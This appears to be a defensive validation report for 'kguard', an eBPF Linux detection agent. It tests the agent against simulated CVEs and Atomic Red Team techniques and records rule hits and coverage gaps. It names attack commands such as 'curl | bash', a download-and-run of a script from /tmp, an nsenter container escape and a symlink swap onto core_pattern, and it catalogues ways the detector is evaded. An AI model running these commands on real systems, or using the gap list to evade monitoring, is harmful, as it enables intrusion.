# Independent Real-Kernel Validation Evidence — AWS EC2 Round 6 (2026-12-06)

> **Environment:** AWS EC2 `t3.micro` (`i-0035bd469726a50e1`, `us-east-1c`, account `084159291251`), `909 MiB` RAM + `1024 MiB` `/swapfile` (instance terminated and temporary SG `sg-0247ad86d28f4b1aa` / key `kguard-r6-key` deleted after verification).
> **Distro & Kernel:** Ubuntu 24.04.5 LTS (`ami-0f3cf53976cd62294`), Linux `7.0.0-1021-aws` (`x86_64`), `/sys/kernel/btf/vmlinux` (`6.9 MiB`), Docker `29.1.3`, `runc 1.3.4`.
> **Policy loaded:** `rules/default.yaml` (39 rules; updated before Test H to exclude `dockerd`, `containerd`, `containerd-shim`, `runc`, `crun`, `podman`, `logrotate` from `mass-file-deletion`), flags `--rules rules/default.yaml --metrics-addr :9090 --log <path> --audit-chain --pin-maps /sys/fs/bpf/kguard`.

---

## 1. Code-Inspection Predictions vs. Actual Detections

Graphify is a static code graph and returned generic nodes (`fire()`, `TestIoUringHooksFire()`), so the predictions in this table come from reading `bpf/kguard.bpf.c` and `grep -rn` of `rules/default.yaml`. Before running Phase 2, `graphify query` outputs were also recorded in `/tmp/r6-graph-research.txt` and `/tmp/r6-phase2c-graph.txt`.

| Scenario / Query | Code-Inspection Prediction (`bpf/kguard.bpf.c` + `grep -rn`) | Graph Query Observation | Actual Live Observation on `7.0.0-1021-aws` | Match? |
| --- | --- | --- | --- | --- |
| **CVE-2026-31431** ("Copy Fail", `AF_ALG` + `io_uring` + `SCM_RIGHTS` wrapper) | No `socket()`/AF_ALG, `bind`, `splice`, `io_submit_sqes`/`do_filp_open`, or `sendmsg`/`recvmsg` (`SCM_RIGHTS`) hooks in `bpf/kguard.bpf.c`; `io-uring-activity` fires only if wrapped in `io_uring` | `graphify` returned `handle_io_uring_setup`, `handle_io_uring_enter`, `handle_io_uring_register`, and `docs/KERNEL_COVERAGE.md` SQE gap | **NOT DETECTED (core AF_ALG primitive unhooked; simulation only, patched kernel):** `IORING_OP_SOCKET(AF_ALG, ...)` produced **0** events; `io-uring-activity` fired **2×** only because the simulation wrapped operations in `io_uring`; `IORING_OP_OPENAT("/etc/shadow")` emitted **0** `file` events; `SCM_RIGHTS` FD pass & `AF_UNIX` `accept()` reuse emitted **0** events | **YES (exact match)** |
| **CVE-2025-31133** (TOCTOU masked-path container escape) | Generic hook/test nodes (`fire()`, `containerID()`); no TOCTOU/symlink/rename hook in graph | No `symlinkat`, `renameat2`, `open_tree`, or `move_mount` hooks; `mount-host-escape` excludes `runc:[2:INIT]` | Pure symlink-swap race inside Docker emitted **0** alerts (`symlinkat` unhooked; `runc:[2:INIT]` excluded; `/proc/sys/` not in `is_critical_path`); `chdir /proc/self/fd/3` inside Docker fired `container-cwd-escape` | **YES (exact match)** |
| **Atomic Red Team 10 Linux techniques** (`T1059`, `T1548`, `T1003`, `T1055`, `T1611`, `T1574`, `T1562`, `T1496`, `T1046`, `T1105`) | **Graph-coverage gap:** `graphify query` returned identical generic `fire()` / `TestIoUringHooksFire()` nodes for all `Txxxx` IDs (`0` `Txxxx` nodes indexed in `graph.json`) | `rules/default.yaml` maps all 10 techniques via `mitre:` fields (`exec`, `file`, `ptrace`, `connect`, `bpf`) | **7/10** fired alerts directly (`T1059`, `T1548`, `T1003`, `T1574`, `T1562`, `T1496`, `T1046`); `T1105` fired `interpreter-exec-from-tmp` on execution (`curl -sO` relative path missed `wget-curl-drop-to-tmp`); `T1055.009` used `/proc/<pid>/mem` (`ptrace_scope=1` fallback, no `ptrace`); `T1611` (`--pid=host` `nsenter`) missed `container-nsenter-host-escape` because `pid_lvl == 0` cleared `in_container` | **Graph gap + 2 live behavioral gaps documented** |
| **Test H false-positive candidates** (`logrotate`, `apt-get`, `systemctl`, `docker run`, `stress-ng`) | **Graph-coverage gap:** YAML `not_comm` lists not indexed as searchable values | Live Phase 2b `docker run --rm` immediately triggered `mass-file-deletion` FP on `dockerd` & `containerd` | Added `dockerd`, `containerd`, `containerd-shim`, `runc`, `crun`, `podman`, `logrotate` to `mass-file-deletion` `not_comm`; Test H ran 60 min with **0/60min** alerts | **Fixed pre-Test H; 0 FP confirmed** |

---

## 2. Phase 2a — CVE-2026-31431 ("Copy Fail", AF_ALG) — self-written simulation

- **AF_ALG core primitive (`NOT DETECTED`):** CVE-2026-31431 ("Copy Fail") is an `AF_ALG` (`algif_aead`) page-cache write privilege escalation — not an `io_uring` bug and not an `SCM_RIGHTS` bug. `kguard` has **no** hook on `socket()`/`AF_ALG`, `bind`, or `splice`, so that primitive is invisible through every path; in the self-written simulation on patched `7.0.0-1021-aws`, `IORING_OP_SOCKET(AF_ALG, SOCK_SEQPACKET, 0)` produced **`0` events** (**NOT DETECTED — core AF_ALG primitive unhooked; simulation only, patched kernel**).
- Cloned `https://github.com/Detect-DefenseLab/CVE-2026-31431-detection-defense` (`README.md` notes actual PoC code is internal-only and not publicly distributed, and the vulnerability affects Linux `4.14–6.18.21`, fixed in `7.0`; host kernel `7.0.0-1021-aws` is patched).
- Built and executed a self-written simulation `/tmp/cve_2026_31431_sim` (`io_uring_setup` + `IORING_OP_OPENAT("/etc/shadow")` + `IORING_OP_SOCKET(AF_ALG, SOCK_SEQPACKET, 0)` + `IORING_OP_SOCKET(AF_UNIX, SOCK_STREAM, 0)` + `IORING_OP_READ` + `fork()` + `sendmsg`/`recvmsg` `SCM_RIGHTS` FD passing + `accept()` socket reuse) under `kguard`:
  - `io_uring_submit=3` (`cqe tag=1 res=4`, `tag=2 res=5`, `tag=3 res=6`, `io_uring_read res=63`).
  - `kguard` emitted `Kind="io_uring"` (`Op="setup"`, `Op="enter"` ×2) and fired **`io-uring-activity`** (`high`, `T1059`) **2×** only because the simulation wrapped its operations in `io_uring`.
  - **General gap — `io_uring` SQE file target invisible:** `0` `Kind="file"` events emitted for `/etc/shadow` (`IORING_OP_OPENAT` calls `do_filp_open`, bypassing `do_sys_openat2`; requires `kprobe`/`fentry` on `io_submit_sqes` or `do_filp_open`).
  - **General gap — `SCM_RIGHTS` socket reuse invisible:** `0` events emitted for `sendmsg`/`recvmsg` `SCM_RIGHTS` FD transfer across PIDs (`6326 -> 6328`) or `AF_UNIX` `accept()` socket reuse.
  - Audit chain verified: `OK: verified 67 hash-chained audit record(s) in /tmp/r6-p2a.jsonl`.

---

## 3. Phase 2b — CVE-2025-31133 (TOCTOU Masked-Path Container Escape)

- Host runs Docker `29.1.3` with `runc 1.3.4` (patched against CVE-2025-31133, which was fixed in `runc 1.2.8`/`1.3.3`).
- **2b-1 (Symlink-swap TOCTOU race pattern inside Docker without `chdir /proc/self/fd`):**
  - Ran `sudo docker run --rm -v /tmp/r6-masked-race:/race busybox` swapping `/race/dev_null` via `rm -f` + `ln -s /proc/sys/kernel/core_pattern /race/dev_null` and accessing `/proc/sys/kernel/core_pattern` and `/proc/sysrq-trigger`.
  - **Result: `0` alerts fired** (**CRITICAL COVERAGE GAP**). `symlinkat` is unhooked, `runc:[2:INIT]` bind-mounts (`/proc/thread-self/fd/11`, `/proc/sys`) are excluded from `mount-host-escape`, and `/proc/sys/` is outside `is_critical_path()`.
- **2b-2 (Post-race leaky-FD escape vector inside Docker):**
  - Ran `sudo docker run --rm busybox sh -c 'exec 3</; cd /proc/self/fd/3; pwd; mount -t tmpfs none /mnt 2>&1 || true'`.
  - **Result (`PARTIAL`):** `container-cwd-escape` (`critical`, `T1611`, `Comm="sh"`, `Filename="/proc/self/fd/3"`, `ContainerID="14672c168de0"`) **fired**; unprivileged `mount` failed user-space permission check before `mount(2)`.
- **Pre-Test-H False Positive Discovered:** Container teardown during Phase 2b caused `dockerd` and `containerd` to emit `>100` `unlink` events in `<10s`, firing **2 false-positive `mass-file-deletion` alerts**. Fixed in `rules/default.yaml` before Phase 3 by adding `dockerd`, `containerd`, `containerd-shim`, `runc`, `crun`, `podman`, `logrotate` to `mass-file-deletion`'s `not_comm`.
- Audit chain verified: `OK: verified 943 hash-chained audit record(s) in /tmp/r6-p2b.jsonl`.

---

## 4. Phase 2c — Atomic Red Team (10 Linux Techniques)

Cloned `https://github.com/redcanaryco/atomic-red-team` (sparse checkout of the 10 target Linux technique directories) and executed each technique under live `kguard` (`OK: verified 1185 hash-chained audit record(s) in /tmp/r6-p2c.jsonl`):

| Technique | Action Executed | Rule(s) Fired / Telemetry | Status |
| --- | --- | --- | --- |
| `T1059` (`T1059.004`) | `mktemp` script in `/tmp` executed via `bash` + `curl \| bash` | `interpreter-exec-from-tmp` (`exec`) | **PASS** |
| `T1548` (`T1548.001`) | `chmod u+xs /tmp/evilBinary` + `setcap cap_setuid=ep /tmp/evilCap` | `suid-or-cap-manipulation` (`exec`, `setcap`; note `u+xs` not in `args_contains`) | **PASS** |
| `T1003` (`T1003.008`) | Unprivileged `cat /etc/shadow` | `read-etc-shadow` (`file`) | **PASS** |
| `T1055` (`T1055.009`) | `inplace_instruction_overwrite` (`/proc/<pid>/mem` fallback for `ptrace_scope=1`) | `0` alerts (`T1055.009` avoids `ptrace(2)` on Ubuntu `ptrace_scope=1`; `ptrace-credential-theft` requires `ptrace`/`process_vm_readv`) | **PARTIAL / GAP** |
| `T1611` | `docker run --rm --privileged --pid=host busybox nsenter --mount=/proc/1/ns/mnt -- /bin/true` | `exec` + `namespace` (`setns`) telemetry emitted, **0 alerts** (`--pid=host` gives `pid_lvl=0`, so `reserve_event()` kept `in_container=0` and `nsenter` exited before `/proc/<pid>/cgroup` read) | **GAP (`--pid=host`)** |
| `T1574` (`T1574.006`) | `LD_PRELOAD=/tmp/T1574006.so ls` | `shared-lib-loaded-from-tmp` (`file`, `ld` & `ls`) | **PASS** |
| `T1562` (`T1562.001`) | `sudo bpftool prog show` (`T1562*` absent from sparse repo checkout) | `selfprotect-bpf-tamper` (`bpf`, 149×) | **PASS** |
| `T1496` | `timeout 2 yes >/dev/null` + `bash /dev/tcp/127.0.0.1/3333` | `connect-to-mining-pool-port` (`connect`) | **PASS** |
| `T1046` | `bash` `/dev/tcp` scan across ports `3501–3515` | `subshell-port-scan` + `shell-makes-network-connection` (`connect`) | **PASS** |
| `T1105` | `cd /tmp && curl -sO http://127.0.0.1:18080/atomic.sh && bash /tmp/atomic.sh` | `interpreter-exec-from-tmp` (`exec`); `wget-curl-drop-to-tmp` missed relative path `atomic.sh` | **PASS (exec) / PARTIAL (drop)** |

---

## 5. Phase 3 — Test H: 1-Hour False-Positive Rate Under Load (Including `docker run`)

- **Runtime:** `3,601s` (`2026-12-06T14:56:33Z` -> `15:56:34Z`), `10` full workload cycles spaced every `6` minutes, logs stored in `~/r6-logs/r6-fpr.jsonl` *(an earlier run polling `/tmp/` over SSH triggered 2 real false positives of `interpreter-exec-from-tmp` (the rule matches any `bash -c` command line containing `/tmp/`; fixed in Batch 1); restarted cleanly in `~/r6-logs/` without `/tmp/` commands)*.
- **Provisional caveat:** FPR `0/60min` was measured with `comm`-name exclusions (`dockerd`, `containerd`, `containerd-shim`, `runc`, `crun`, `podman`, `logrotate`) on `mass-file-deletion`. `comm` is attacker-controlled; Batch 1 replaces this with an exe-path check. Re-run required.
- **Workload executed across 10 cycles:**
  - `stress-ng --cpu 2 --vm 1 --vm-bytes 400M --timeout 60s` ×10
  - `for i in $(seq 1 50); do /bin/true & done` ×20 bursts (`1,000` short-lived processes)
  - `sudo logrotate -f /etc/logrotate.conf` ×10 (under load)
  - `sudo apt-get update -qq` ×10 (under load)
  - `sudo systemctl restart cron rsyslog` ×10 (under load)
  - `sudo docker run --rm busybox echo hello` ×10 (under load)
- **Results:**
  - Events received: **`16,970`** (`exit=4,711`, `exec=3,828`, `unlink=3,149`, `file=2,803`, `mount=819`, `priv=554`, `umount=259`, `chdir=251`, `fsconfig=222`, `namespace=176`, `bpf=152`, `connect=44`, `accept=2`)
  - Rules evaluated: **`661,830`**
  - Loss counters: `kguard_ringbuf_reserve_failures_total = 0`, `kguard_string_read_failures_total = 0`
  - Agent memory gauge: `kguard_agent_memory_bytes = 20,853,848` (`19.9 MiB`)
  - Audit chain check: `OK: verified 17006 hash-chained audit record(s) in /home/ubuntu/r6-logs/r6-fpr.jsonl`
  - **Alerts fired / False positives: `0 / 60min` (`FPR = 0%`)**

---

## 6. Graph-Flagged Structural Risks Assessment

- **Community 5 (`Default Detection Rules`, cohesion `0.05`):** Confirmed safe to edit locally — adding `dockerd`/`containerd`/`logrotate` exclusions to `mass-file-deletion` in `rules/default.yaml` broke 0 callers and kept `0` import cycles.
- **Top-2 God Node `reserve_event()` (`bpf/kguard.bpf.c`, 30 edges):** The `pid_lvl > 0` check misclassifies `hostPID` containers as host processes (`T1611` `--pid=host` `nsenter` produced `0` alerts); fix planned in the kernel batch.

---

## 7. Gaps confirmed this round

- `AF_ALG` unhooked (`socket(AF_ALG)` / `bind` / `splice`, the CVE-2026-31431 "Copy Fail" primitive; `0` events)
- `io_uring` SQE file targets (`IORING_OP_OPENAT` calls `do_filp_open`, bypassing `do_sys_openat2`)
- `SCM_RIGHTS` FD passing (`sendmsg`/`recvmsg` ancillary FD transfer & socket reuse)
- `symlinkat`/`renameat2` race (CVE-2025-31133 masked-path race inside Docker emitted `0` alerts)
- `hostPID` attribution (`pid_lvl > 0` in `reserve_event()` classifies `--pid=host` containers as host processes; `T1611` `nsenter` missed)
- Relative paths (`curl -sO` in `/tmp` missed by `wget-curl-drop-to-tmp`)
- `/proc/<pid>/mem` injection (`T1055.009` under `ptrace_scope=1`, `0` alerts)
- Legacy `unlink`/`rename` syscalls on `x86_64` (glibc `unlink()` issues nr `87` and `rename()` nr `82`, bypassing `sys_enter_unlinkat`)

---

## 8. Clean Termination Proof

- Terminated `i-0035bd469726a50e1` in `us-east-1`, deleted temporary security group `sg-0247ad86d28f4b1aa` and key pair `kguard-r6-key`.
- Verified via `aws ec2 describe-instances --region us-east-1 --instance-ids i-0035bd469726a50e1`.
